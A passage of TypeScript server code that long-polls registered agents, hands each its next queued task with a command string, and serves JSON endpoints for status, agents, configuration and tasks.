    if (!agentId) {
      res.writeHead(400);
      res.end(JSON.stringify({ error: 'missing agent id' }));
      return;
    }

    const agent = this.agents.get(agentId);
    if (!agent) {
      res.writeHead(404);
      res.end(JSON.stringify({ error: 'agent not found' }));
      return;
    }

    // Long-poll: hold connection until a task is available or timeout
    const timeout = setTimeout(() => {
      if (this.pollClients.has(agentId)) {
        this.pollClients.set(agentId, (this.pollClients.get(agentId) || []).filter((r) => r !== res));
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ status: 'timeout' }));
      }
    }, 25000);

    const nextTask = agent.tasks.find((t) => t.status === 'queued');
    if (nextTask) {
      clearTimeout(timeout);
      nextTask.status = 'sent';
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ status: 'ok', task: { id: nextTask.id, command: nextTask.command } }));
      return;
    }

    // Hold connection
    if (!this.pollClients.has(agentId)) {
      this.pollClients.set(agentId, []);
    }
    this.pollClients.get(agentId)!.push({ res, timeout });
  }

  private handleApi(pathname: string, query: any, body: string, method: string, res: http.ServerResponse) {
    const respond = (data: any, code = 200) => {
      res.writeHead(code, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify(data));
    };

    try {
      switch (pathname) {
        case '/api/status':
          respond({
            running: this.running,
            agents: this.agents.size,
            tasks: this.tasks.size,
            config: this.getPublicConfig(),
          });
          break;

        case '/api/agents':
          respond(this.getAgents());
          break;

        case '/api/config':
          if (method === 'POST') {
            const updates = JSON.parse(body);
            this.updateConfig(updates);
            respond({ status: 'ok', config: this.getPublicConfig() });
          } else {
            respond(this.getPublicConfig());
          }
          break;

        case '/api/tasks':
          respond(this.getTasks(query.agentId as string));
          break;

        default:
          respond({ error: 'unknown endpoint' }, 404);
      }
    } catch (err: any) {
      respond({ error: err.message }, 500);
    }
  }
}
